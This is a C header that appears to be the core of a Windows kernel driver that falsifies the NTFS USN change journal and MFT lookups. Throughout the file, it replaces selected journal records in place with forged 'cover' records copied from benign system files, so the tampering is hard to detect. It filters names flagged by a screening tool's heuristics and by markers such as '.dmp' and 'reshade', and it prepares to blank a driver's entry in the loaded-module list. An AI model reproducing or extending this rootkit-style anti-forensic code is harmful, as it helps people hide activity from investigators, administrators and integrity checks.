// language: C, file: usn_filter_core.h, target: shared (kernel driver, controller, unit test, probe)
// Pure logic: USN_RECORD_V2/V3 parsing, length-preserving in-place cover substitution, FNV-1a 64
// name hashing, and raw NTFS FILE-record ($FILE_NAME) scanning. No OS headers, no allocation, no
// locks. Caller owns the buffer, the template bank and the policy.

#ifndef USN_FILTER_CORE_H
#define USN_FILTER_CORE_H

#include "usn_types.h"

#if !defined(_NTDDK_) && !defined(_NTIFS_) && !defined(_KERNEL_MODE)
// Usermode host/tools: RtlUpcaseUnicodeChar resolves to ntdll.dll. wdm.h declares it in kernel.
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
DECLSPEC_IMPORT WCHAR __stdcall RtlUpcaseUnicodeChar(WCHAR SourceCharacter);
#endif

#define USN_FNV_OFFSET 14695981039346656037ULL
#define USN_FNV_PRIME  1099511628211ULL

// USN_REASON_* bits used by callers for logging / learning (kept out of the way of ntifs.h).
#ifndef USN_REASON_FILE_CREATE
#define USN_REASON_FILE_CREATE 0x00000100u
#endif
#ifndef USN_REASON_FILE_DELETE
#define USN_REASON_FILE_DELETE 0x00000200u
#endif
#ifndef USN_REASON_RENAME_OLD
#define USN_REASON_RENAME_OLD   0x00001000u
#endif
#ifndef USN_REASON_RENAME_NEW
#define USN_REASON_RENAME_NEW   0x00002000u
#endif
#ifndef USN_REASON_CLOSE
#define USN_REASON_CLOSE        0x80000000u
#endif

// Cover-record templates are harvested from real benign system files (FileReferenceNumber,
// parent directory FileReferenceNumber, attributes and basename). 128 templates hold up to two
// names for every basename length 1..64; kernel builds pick by length, host tests supply a small
// local bank.
#define USN_COVER_MAX_TEMPLATES 128u
#define USN_COVER_NAME_CHARS    128u

typedef struct usn_cover_template {
    usn_u64 frn;
    usn_u64 parent_frn;
    usn_u32 attributes;
    usn_u16 name_chars;
    usn_u16 name[USN_COVER_NAME_CHARS];
} usn_cover_template;

static inline usn_u16 usn_rd16(const usn_u8 *p) {
    return (usn_u16)((usn_u16)p[0] | ((usn_u16)p[1] << 8));
}

static inline usn_u32 usn_rd32(const usn_u8 *p) {
    return (usn_u32)p[0] | ((usn_u32)p[1] << 8) | ((usn_u32)p[2] << 16) | ((usn_u32)p[3] << 24);
}

static inline usn_u64 usn_rd64(const usn_u8 *p) {
    usn_u64 v = 0;
    for (int i = 7; i >= 0; --i) v = (v << 8) | (usn_u64)p[i];
    return v;
}

// FNV-1a 64 over a UTF-16 code unit folded to its invariant uppercase form via the NLS upcase
// table (RtlUpcaseUnicodeChar at PASSIVE_LEVEL). ASCII 'a'..'z' map to 'A'..'Z' and non-ASCII
// BMP letters map so NTFS's case-insensitive names produce the same hash. Two bytes are hashed
// per unit (low, high). Kernel builds override USN_FOLD_UNIT with a nonpaged lookup table
// because the completion path runs at <= DISPATCH_LEVEL where RtlUpcaseUnicodeChar is illegal.
#ifdef USN_FOLD_UNIT
static inline usn_u16 usn_fold_unit(usn_u16 c) {
    return (usn_u16)USN_FOLD_UNIT(c);
}
#else
static inline usn_u16 usn_fold_unit(usn_u16 c) {
    return (usn_u16)RtlUpcaseUnicodeChar((WCHAR)c);
}
#endif

static inline usn_u64 usn_hash_unit(usn_u64 h, usn_u16 c) {
    c = usn_fold_unit(c);
    h ^= (usn_u64)(c & 0xFFu);
    h *= USN_FNV_PRIME;
    h ^= (usn_u64)(c >> 8);
    h *= USN_FNV_PRIME;
    return h;
}

static inline usn_u64 usn_hash_name(const usn_u16 *name, usn_u16 byte_length) {
    usn_u64 h = USN_FNV_OFFSET;
    usn_u32 units = (usn_u32)byte_length / 2u;
    for (usn_u32 i = 0; i < units; ++i) h = usn_hash_unit(h, name[i]);
    return h;
}

// Hash of a NUL-terminated ASCII basename (same value as usn_hash_name on the widened string).
static inline usn_u64 usn_hash_ascii(const char *s) {
    usn_u64 h = USN_FNV_OFFSET;
    for (; *s; ++s) h = usn_hash_unit(h, (usn_u16)(unsigned char)*s);
    return h;
}

// True when the UTF-16 basename holds a code unit outside 7-bit ASCII. Phantom's "Unicode
// Bypass" heuristics flag these; USN_POLICY_DROP_UNICODE hides them from journal readers.
static inline int usn_name_has_non_ascii(const usn_u16 *name, usn_u16 byte_length) {
    if (!name) return 0;
    usn_u32 units = (usn_u32)byte_length / 2u;
    for (usn_u32 i = 0; i < units; ++i) {
        if (name[i] >= 0x80u) return 1;
    }
    return 0;
}

// Case-insensitive (invariant upcase) substring search over UTF-16 code units. Used for
// substring rules such as ".dmp" or "reshade" so unknown random basenames with known markers
// are dropped alongside exact basename hashes. O(units * needle_chars), bounded by caller.
static inline int usn_name_contains_folded(const usn_u16 *name, usn_u16 byte_length,
                                           const usn_u16 *needle, usn_u32 needle_chars) {
    if (!name || !needle || needle_chars == 0) return 0;
    usn_u32 units = (usn_u32)byte_length / 2u;
    if (units < needle_chars) return 0;
    for (usn_u32 start = 0; start + needle_chars <= units; ++start) {
        usn_u32 j = 0;
        while (j < needle_chars &&
               usn_fold_unit(name[start + j]) == usn_fold_unit(needle[j])) {
            ++j;
        }
        if (j == needle_chars) return 1;
    }
    return 0;
}

// Case-insensitive prefix match: folded candidate units vs an already-upcased prefix. Used by
// the BAM guard's device-path rules (candidate is the full value name path).
static inline int usn_prefix_match_folded(const usn_u16 *candidate, usn_u32 candidate_chars,
                                          const usn_u16 *prefix, usn_u32 prefix_chars) {
    if (!candidate || !prefix || prefix_chars == 0 || candidate_chars < prefix_chars) return 0;
    for (usn_u32 i = 0; i < prefix_chars; ++i) {
        if (usn_fold_unit(candidate[i]) != prefix[i]) return 0;
    }
    return 1;
}

// True when a counted UTF-16 path ends in ".exe" (case-insensitive). Kept for callers/tests that
// only have a path; the lineage guard classifies loaded images by their PE header instead so
// renamed executables, .scr/.com and other extensions are covered.
static inline int usn_path_is_exe_folded(const usn_u16 *path, usn_u32 chars) {
    if (!path || chars < 5u) return 0;
    const usn_u16 *ext = path + chars - 4u;
    return ext[0] == (usn_u16)'.' &&
           usn_fold_unit(ext[1]) == usn_fold_unit((usn_u16)'e') &&
           usn_fold_unit(ext[2]) == usn_fold_unit((usn_u16)'x') &&
           usn_fold_unit(ext[3]) == usn_fold_unit((usn_u16)'e');
}

// True when the mapped buffer starts with a valid PE image header that is an executable (not a
// DLL): MZ, bounded e_lfanew, PE\0\0, IMAGE_FILE_EXECUTABLE_IMAGE set and IMAGE_FILE_DLL clear.
// Used on IMAGE_INFO.ImageBase in the load-image notify so the extension is irrelevant.
static inline int usn_pe_is_exe_image(const void *base, size_t size) {
    if (!base || size < 0x40u) return 0;
    const usn_u8 *p = (const usn_u8 *)base;
    if (p[0] != 'M' || p[1] != 'Z') return 0;
    usn_u32 lfanew = usn_rd32(p + 0x3Cu);
    if (lfanew < 0x40u || (size_t)lfanew + 24u > size) return 0;
    if (p[lfanew] != 'P' || p[lfanew + 1] != 'E' || p[lfanew + 2] != 0 || p[lfanew + 3] != 0)
        return 0;
    usn_u16 chars = usn_rd16(p + lfanew + 22u); // IMAGE_FILE_HEADER.Characteristics
    if ((chars & 0x0002u) == 0u) return 0;       // IMAGE_FILE_EXECUTABLE_IMAGE
    if ((chars & 0x2000u) != 0u) return 0;       // IMAGE_FILE_DLL
    return 1;
}

// Validate an LDR_DATA_TABLE_ENTRY name pair before zeroing: both lengths even and bounded, both
// end in ".sys" (folded), FullDllName contains a backslash, BaseDllName has no backslash, and
// BaseDllName equals the tail of FullDllName after its last backslash (case-insensitive).
static inline int usn_ldr_names_valid(const usn_u16 *full, usn_u32 full_bytes,
                                      const usn_u16 *base, usn_u32 base_bytes) {
    if (!full || !base) return 0;
    if (full_bytes < 12u || base_bytes < 10u) return 0;
    if (full_bytes > 0x400u || base_bytes > 0x400u) return 0;
    if ((full_bytes & 1u) != 0u || (base_bytes & 1u) != 0u) return 0;
    if (base_bytes > full_bytes) return 0;
    usn_u32 full_chars = full_bytes / 2u, base_chars = base_bytes / 2u;
    // Both end in ".sys" (dot is literal, extension letters folded).
    const usn_u16 *fe = full + full_chars - 4u;
    const usn_u16 *be = base + base_chars - 4u;
    if (fe[0] != (usn_u16)'.' || be[0] != (usn_u16)'.') return 0;
    const usn_u16 ext[3] = { (usn_u16)'s', (usn_u16)'y', (usn_u16)'s' };
    for (usn_u32 i = 0; i < 3u; ++i) {
        if (usn_fold_unit(fe[1u + i]) != usn_fold_unit(ext[i])) return 0;
        if (usn_fold_unit(be[1u + i]) != usn_fold_unit(ext[i])) return 0;
    }
    usn_u32 last_slash = 0xFFFFFFFFu;
    for (usn_u32 i = 0; i < full_chars; ++i) {
        if (full[i] == (usn_u16)'\\' || full[i] == (usn_u16)'/') last_slash = i;
    }
    if (last_slash == 0xFFFFFFFFu || last_slash + 1u > full_chars) return 0;
    for (usn_u32 i = 0; i < base_chars; ++i) {
        if (base[i] == (usn_u16)'\\' || base[i] == (usn_u16)'/' || base[i] == (usn_u16)':') return 0;
    }
    usn_u32 tail_chars = full_chars - (last_slash + 1u);
    if (tail_chars != base_chars) return 0;
    for (usn_u32 i = 0; i < base_chars; ++i) {
        if (usn_fold_unit(full[last_slash + 1u + i]) != usn_fold_unit(base[i])) return 0;
    }
    return 1;
}

// True when a counted UTF-16 path matches one of the folded drive-alias targets: the caller
// supplies a table of 26 folded device-path targets (empty length = drive not mounted) and gets
// the resolved path in out (folded, NUL-terminated). "C:\..." -> "<target>\...".
static inline int usn_drive_alias_resolve(const usn_u16 *path, usn_u32 chars,
                                          const usn_u16 *const *targets,
                                          const usn_u32 *target_lens,
                                          usn_u16 *out, usn_u32 out_cap, usn_u32 *out_chars) {
    *out_chars = 0;
    if (!path || !targets || !target_lens || !out || chars < 3u || out_cap == 0u) return 0;
    if (path[1] != (usn_u16)':' || (path[2] != (usn_u16)'\\' && path[2] != (usn_u16)'/')) return 0;
    usn_u16 c = usn_fold_unit(path[0]);
    if (c < (usn_u16)'A' || c > (usn_u16)'Z') return 0;
    usn_u32 idx = (usn_u32)(c - (usn_u16)'A');
    usn_u32 tl = target_lens[idx];
    const usn_u16 *t = targets[idx];
    if (tl == 0u || !t) return 0;
    usn_u32 rest = chars - 2u; // keeps the leading separator
    if (tl + rest + 1u > out_cap || tl + rest > 0x7FFFFFFFu) return 0;
    for (usn_u32 i = 0; i < tl; ++i) out[i] = t[i];
    for (usn_u32 i = 0; i < rest; ++i) {
        usn_u16 ch = path[2u + i];
        if (ch == (usn_u16)'/') ch = (usn_u16)'\\';
        out[tl + i] = usn_fold_unit(ch);
    }
    out[tl + rest] = 0;
    *out_chars = tl + rest;
    return 1;
}

typedef struct usn_record_view {
    usn_u32 record_length;
    usn_u16 major_version;
    usn_u16 minor_version;
    usn_u64 frn;              // FileReferenceNumber (low 64 bits for V3)
    usn_u64 parent_frn;       // ParentFileReferenceNumber (low 64 bits for V3)
    usn_i64 usn;
    usn_i64 timestamp;        // journal timestamp (FILETIME)
    usn_u32 reason;
    usn_u32 file_attributes;
    const usn_u16 *file_name;
    usn_u16 file_name_length; // bytes
} usn_record_view;

// Fills *v for USN_RECORD_V2 / USN_RECORD_V3. Returns 1 on a well-formed supported record,
// 0 when the record is malformed, unknown-major (e.g. V4) or truncated. Callers keep the raw
// bytes of any record that returns 0.
static inline int usn_record_parse(const usn_u8 *rec, usn_u32 avail, usn_record_view *v) {
    if (avail < 60u) return 0;
    usn_u32 len = usn_rd32(rec);
    if (len < 60u || len > avail || (len & 3u)) return 0;

    usn_u16 major = usn_rd16(rec + 4);
    usn_u32 header_len, reason_off, attr_off, namelen_off, nameoff_off;
    if (major == 2u) {
        header_len = 60u;
        reason_off = 40u; attr_off = 52u; namelen_off = 56u; nameoff_off = 58u;
    } else if (major == 3u) {
        header_len = 76u;
        if (len < header_len) return 0;
        reason_off = 56u; attr_off = 68u; namelen_off = 72u; nameoff_off = 74u;
    } else {
        return 0;
    }

    usn_u16 name_len = usn_rd16(rec + namelen_off);
    usn_u16 name_off = usn_rd16(rec + nameoff_off);
    if ((name_len & 1u) || (usn_u32)name_off < header_len || (usn_u32)name_off > len ||
        (usn_u32)name_off + (usn_u32)name_len > len) {
        return 0;
    }

    v->record_length = len;
    v->major_version = major;
    v->minor_version = usn_rd16(rec + 6);
    v->frn = usn_rd64(rec + 8);
    v->parent_frn = (major == 2u) ? usn_rd64(rec + 16) : usn_rd64(rec + 24);
    v->usn = (usn_i64)usn_rd64(rec + ((major == 2u) ? 24u : 40u));
    v->timestamp = (usn_i64)usn_rd64(rec + ((major == 2u) ? 32u : 48u));
    v->reason = usn_rd32(rec + reason_off);
    v->file_attributes = usn_rd32(rec + attr_off);
    v->file_name = (const usn_u16 *)(const void *)(rec + name_off);
    v->file_name_length = name_len;
    return 1;
}

// Return nonzero to drop the record.
typedef int (*usn_drop_fn)(void *ctx, const usn_record_view *rec);
typedef int (*usn_match_fn)(void *ctx, const usn_record_view *rec);

typedef struct usn_scrub_result {
    usn_u32 length;          // always the original buffer length (in-place substitution)
    usn_u32 records_seen;    // parseable V2/V3 records encountered
    usn_u32 records_dropped; // parseable records replaced by cover records
    usn_u32 records_kept;    // parseable records left untouched
    usn_u32 records_skipped; // framed records unparseable/unknown (left untouched here; caller fails closed)
    usn_u32 framing_error;   // bytes remain that are not whole parseable frames (caller fails closed)
    usn_i64 next_usn;        // header cursor, untouched (0 when header_len == 0)
    int renumbered;          // always 0: offsets/cursors are never rewritten; kept for ABI
    usn_u32 cover_bytes;     // bytes overwritten by cover records
} usn_scrub_result;

static inline void usn_wr16(usn_u8 *p, usn_u16 v) {
    p[0] = (usn_u8)v;
    p[1] = (usn_u8)(v >> 8);
}

static inline void usn_wr32(usn_u8 *p, usn_u32 v) {
    p[0] = (usn_u8)v;
    p[1] = (usn_u8)(v >> 8);
    p[2] = (usn_u8)(v >> 16);
    p[3] = (usn_u8)(v >> 24);
}

static inline void usn_wr64(usn_u8 *p, usn_u64 v) {
    for (int i = 0; i < 8; ++i) p[i] = (usn_u8)(v >> (8 * i));
}

static inline void usn_zero_bytes(usn_u8 *dst, usn_u32 count) {
    for (usn_u32 i = 0; i < count; ++i) dst[i] = 0;
}

// Rewrites a V2/V3 record's USN field in place. Header offsets: V2 +24, V3 +40.
static inline int usn_record_write_usn(usn_u8 *rec, usn_u32 avail, usn_i64 new_usn) {
    usn_record_view v;
    if (!usn_record_parse(rec, avail, &v)) return 0;
    usn_u32 off = (v.major_version == 2u) ? 24u : 40u;
    usn_wr64(rec + off, (usn_u64)new_usn);
    return 1;
}

// Writes a valid USN_RECORD_V2 or V3 cover record into `rec` with exactly `orig->record_length`
// bytes: same major version, same USN and timestamp, benign CLOSE-based reason, and a real
// harvested template FRN/parent/name when one fits (preferring one whose name length leaves
// only the normal 8-byte alignment padding). Falls back to short real-looking ASCII names
// when the bank is empty or no template fits a very small slot. Returns bytes written or 0.
static inline usn_u32 usn_cover_write(usn_u8 *rec, const usn_record_view *orig,
                                      const usn_cover_template *templates, usn_u32 template_count,
                                      usn_u32 selector) {
    if (!rec || !orig) return 0;
    usn_u32 major = orig->major_version;
    if (major != 2u && major != 3u) return 0;
    usn_u32 header_len = (major == 2u) ? 60u : 76u;
    usn_u32 reclen = orig->record_length;
    if (reclen < header_len || (reclen & 3u)) return 0;

    usn_u32 max_chars = (reclen - header_len) / 2u;
    if (max_chars > USN_COVER_NAME_CHARS) max_chars = USN_COVER_NAME_CHARS;

    const usn_cover_template *chosen = 0;
    usn_u32 chosen_chars = 0;
    if (templates && template_count && max_chars > 0) {
        for (usn_u32 i = 0; i < template_count; ++i) {
            const usn_cover_template *t = &templates[(selector + i) % template_count];
            usn_u32 nc = (usn_u32)t->name_chars;
            if (nc == 0 || nc > max_chars || nc > USN_COVER_NAME_CHARS) continue;
            if (chosen == 0 || nc > chosen_chars) {
                chosen = t;
                chosen_chars = nc;
            }
            // Within the 8-byte alignment slack (0..3 UTF-16 chars): good enough, stop.
            if (chosen_chars + 3u >= max_chars) break;
        }
    }

    usn_u64 frn = 0;
    usn_u64 parent_frn = 5ULL;
    usn_u32 attributes = 0x20u;
    usn_u32 name_chars = 0;
    const usn_u16 *name_src = 0;
    usn_u16 fallback_name[USN_COVER_NAME_CHARS];
    if (chosen != 0) {
        frn = chosen->frn;
        parent_frn = chosen->parent_frn;
        attributes = chosen->attributes ? chosen->attributes : 0x20u;
        name_chars = chosen_chars;
        name_src = chosen->name;
    } else {
        // Empty bank or no template fits (very short slots): synthetic FRN/parent with a real
        // system-file basename prefix when any name slot exists. Length stays exact either way.
        frn = ((usn_u64)0x30ULL << 48) | (0x1000ULL + (usn_u64)(selector & 0xFFFFu));
        parent_frn = 5ULL;
        if (max_chars > 0) {
            static const char *const seeds[] = {
                "at.exe", "bi.dll", "ntdll.dll", "user32.dll", "kernel32.dll", "advapi32.dll",
                "shell32.dll", "aadauthhelper.dll", "ActionCenter.dll",
                "@bitlockertoastimage.png", "@BackgroundAccessToastIcon.png"
            };
            const usn_u32 seed_count = (usn_u32)(sizeof(seeds) / sizeof(seeds[0]));
            const char *seed = seeds[selector % seed_count];
            usn_u32 slen = 0;
            while (seed[slen] != '\0') ++slen;
            name_chars = (slen < max_chars) ? slen : max_chars;
            for (usn_u32 i = 0; i < name_chars; ++i) fallback_name[i] = (usn_u16)(unsigned char)seed[i];
            name_src = fallback_name;
        }
    }

    usn_zero_bytes(rec, reclen);
    usn_wr32(rec + 0, reclen);
    usn_wr16(rec + 4, (usn_u16)major);
    usn_wr16(rec + 6, 0u);
    usn_u32 reason = USN_REASON_CLOSE;
    switch (selector & 3u) {
    case 1u: reason |= 0x00000002u; break; // DATA_EXTEND
    case 2u: reason |= 0x00008000u; break; // BASIC_INFO_CHANGE
    case 3u: reason |= 0x00000004u; break; // DATA_TRUNCATION
    default: break;
    }
    usn_u32 name_bytes = name_chars * 2u;
    usn_u32 reason_off, attr_off;
    if (major == 2u) {
        usn_wr64(rec + 8, frn);
        usn_wr64(rec + 16, parent_frn);
        usn_wr64(rec + 24, (usn_u64)orig->usn);
        usn_wr64(rec + 32, (usn_u64)orig->timestamp);
        reason_off = 40u; attr_off = 52u;
        usn_wr16(rec + 56, (usn_u16)name_bytes);
        usn_wr16(rec + 58, 60u);
    } else {
        usn_wr64(rec + 8, frn);
        usn_wr64(rec + 16, 0ULL);
        usn_wr64(rec + 24, parent_frn);
        usn_wr64(rec + 32, 0ULL);
        usn_wr64(rec + 40, (usn_u64)orig->usn);
        usn_wr64(rec + 48, (usn_u64)orig->timestamp);
        reason_off = 56u; attr_off = 68u;
        usn_wr16(rec + 72, (usn_u16)name_bytes);
        usn_wr16(rec + 74, 76u);
    }
    usn_wr32(rec + reason_off, reason);
    usn_wr32(rec + reason_off + 4u, 0u); // SourceInfo
    usn_wr32(rec + reason_off + 8u, 0u); // SecurityId
    usn_wr32(rec + attr_off, attributes);
    for (usn_u32 i = 0; i < name_chars; ++i) {
        usn_wr16(rec + header_len + i * 2u, name_src[i]);
    }
    return reclen;
}

// In-place, length-preserving scrub of a READ_USN_JOURNAL / READ_UNPRIVILEGED_USN_JOURNAL /
// ENUM_USN_DATA (header_len == 8) or READ_FILE_USN_DATA (header_len == 0) output buffer.
// Every dropped parseable record is overwritten in place by a valid cover record of the same
// byte length, major version, USN and timestamp. Record offsets, the 8-byte NextUsn / NextFrn
// header, and FSCTL_QUERY_USN_JOURNAL state remain untouched: cursors need no translation and
// no ring/eviction state exists. Unparseable framed records and trailing bytes are left as-is.
static inline usn_scrub_result usn_scrub_records_inplace(usn_u8 *buffer, usn_u32 length,
                                                         usn_u32 header_len,
                                                         usn_drop_fn should_drop, void *ctx,
                                                         const usn_cover_template *templates,
                                                         usn_u32 template_count) {
    usn_scrub_result r;
    r.length = length;
    r.records_seen = 0;
    r.records_dropped = 0;
    r.records_kept = 0;
    r.records_skipped = 0;
    r.framing_error = 0;
    r.next_usn = 0;
    r.renumbered = 0;
    r.cover_bytes = 0;
    if (!buffer || header_len > 8u || length < header_len) return r;
    if (header_len == 8u) r.next_usn = (usn_i64)usn_rd64(buffer);

    usn_u32 rd = header_len;
    usn_u32 selector = (usn_u32)(((usn_u64)r.next_usn >> 3) ^ (usn_u64)length);
    while (length - rd >= 4u) {
        usn_u32 reclen = usn_rd32(buffer + rd);
        if (reclen < 60u || (reclen & 3u) || reclen > length - rd) break;
        usn_record_view v;
        if (usn_record_parse(buffer + rd, reclen, &v)) {
            r.records_seen++;
            int drop = (should_drop != 0) && should_drop(ctx, &v);
            if (drop) {
                usn_u32 wrote = usn_cover_write(buffer + rd, &v, templates, template_count, selector);
                selector++;
                if (wrote == reclen) {
                    r.records_dropped++;
                    r.cover_bytes += reclen;
                } else {
                    r.records_kept++;
                }
            } else {
                r.records_kept++;
            }
        } else {
            r.records_skipped++;
        }
        rd += reclen;
    }
    // Any bytes not consumed as complete frames are a framing error. The caller fails closed
    // (header-only journal response / deleted file-USN status), so a truncated or malformed
    // tail can never leak record bytes past the scrubber.
    if (rd != length) r.framing_error = 1u;
    return r;
}

// Applies NTFS update-sequence fixups to an MFT FILE record in place. Returns 1 if the fixups
// were valid, 0 if the record is not a usable FILE record.
static inline int usn_mft_apply_fixups(usn_u8 *record, usn_u32 length) {
    if (!record || length < 48u) return 0;
    if (usn_rd32(record) != 0x454C4946u) return 0; // 'FILE'
    usn_u32 usa_off = (usn_u32)usn_rd16(record + 4);
    usn_u32 usa_count = (usn_u32)usn_rd16(record + 6);
    if (usa_count < 2u || usa_off + usa_count * 2u > length) return 0;
    for (usn_u32 i = 1u; i < usa_count; ++i) {
        usn_u32 sector_end = i * 512u;
        if (sector_end > length) break;
        usn_u16 fix = usn_rd16(record + usa_off + i * 2u);
        usn_wr16(record + sector_end - 2u, fix);
    }
    return 1;
}

// Scans a raw NTFS FILE record (applying fixups in place) for $FILE_NAME attributes whose
// name or parent FRN matches the caller's hidden predicate. `record_frn` is supplied by the
// caller because the MFT header layout varies; the predicate is first offered a view carrying
// only the record FRN (covers directly registered FRNs), then one view per resident $FILE_NAME
// attribute (parent FRN + UTF-16 basename). Returns 1 on the first match.
// Optional outputs for fail-closed callers: *out_valid is 1 only when the record is a fixup-verified
// FILE record with a complete attribute chain (terminated by 0xFFFFFFFF within used/length);
// *out_attr_list is 1 when any $ATTRIBUTE_LIST (type 0x20, resident or not) is present, meaning
// additional $FILE_NAME attributes may live in extension records outside this buffer.
static inline int usn_mft_record_scan_ex(usn_u8 *record, usn_u32 length, usn_u64 record_frn,
                                         usn_match_fn match, void *ctx, int *out_valid,
                                         int *out_attr_list) {
    if (out_valid) *out_valid = 0;
    if (out_attr_list) *out_attr_list = 0;
    if (!record || !match || length < 48u) return 0;
    if (usn_rd32(record) != 0x454C4946u) return 0;
    if (!usn_mft_apply_fixups(record, length)) return 0;

    usn_u32 first = (usn_u32)usn_rd16(record + 20);
    usn_u32 used = usn_rd32(record + 24);
    if (used > length) used = length;
    if (first < 48u || first >= used) return 0;

    usn_record_view probe;
    probe.record_length = length;
    probe.major_version = 3u;
    probe.minor_version = 0u;
    probe.frn = record_frn;
    probe.parent_frn = 0;
    probe.usn = 0;
    probe.timestamp = 0;
    probe.reason = 0;
    probe.file_attributes = 0;
    probe.file_name = 0;
    probe.file_name_length = 0;
    if (match(ctx, &probe)) {
        if (out_valid) *out_valid = 1;
        if (out_attr_list) *out_attr_list = 1; // force caller to still fail closed on malformed tails
        return 1;
    }

    int has_list = 0;
    int terminated = 0;
    usn_u32 off = first;
    while (off + 4u <= used) {
        usn_u32 type = usn_rd32(record + off);
        if (type == 0xFFFFFFFFu) {
            terminated = 1;
            break;
        }
        if (off + 16u > used) return 0;
        usn_u32 alen = usn_rd32(record + off + 4u);
        if (alen < 16u || alen > used - off) return 0;
        if (type == 0x20u) has_list = 1; // $ATTRIBUTE_LIST (resident or non-resident)
        if (record[off + 8u] == 0u && type == 0x30u) { // resident $FILE_NAME
            usn_u32 val_len = usn_rd32(record + off + 16u);
            usn_u32 val_off = (usn_u32)usn_rd16(record + off + 20u);
            if (val_off <= alen && val_len <= alen - val_off && val_len >= 0x44u) {
                const usn_u8 *fn = record + off + val_off;
                usn_u8 fn_len = fn[0x40];
                if (fn_len > 0u && 0x42u + (usn_u32)fn_len * 2u <= val_len) {
                    usn_record_view v = probe;
                    v.parent_frn = usn_rd64(fn);
                    v.file_attributes = usn_rd32(fn + 0x38);
                    v.file_name = (const usn_u16 *)(const void *)(fn + 0x42);
                    v.file_name_length = (usn_u16)((usn_u32)fn_len * 2u);
                    if (match(ctx, &v)) return 1;
                }
            }
        }
        off += alen;
    }
    if (!terminated) return 0;
    if (out_valid) *out_valid = 1;
    if (out_attr_list && has_list) *out_attr_list = 1;
    return 0;
}

static inline int usn_mft_record_hidden(usn_u8 *record, usn_u32 length, usn_u64 record_frn,
                                        usn_match_fn match, void *ctx) {
    return usn_mft_record_scan_ex(record, length, record_frn, match, ctx, 0, 0);
}

#endif
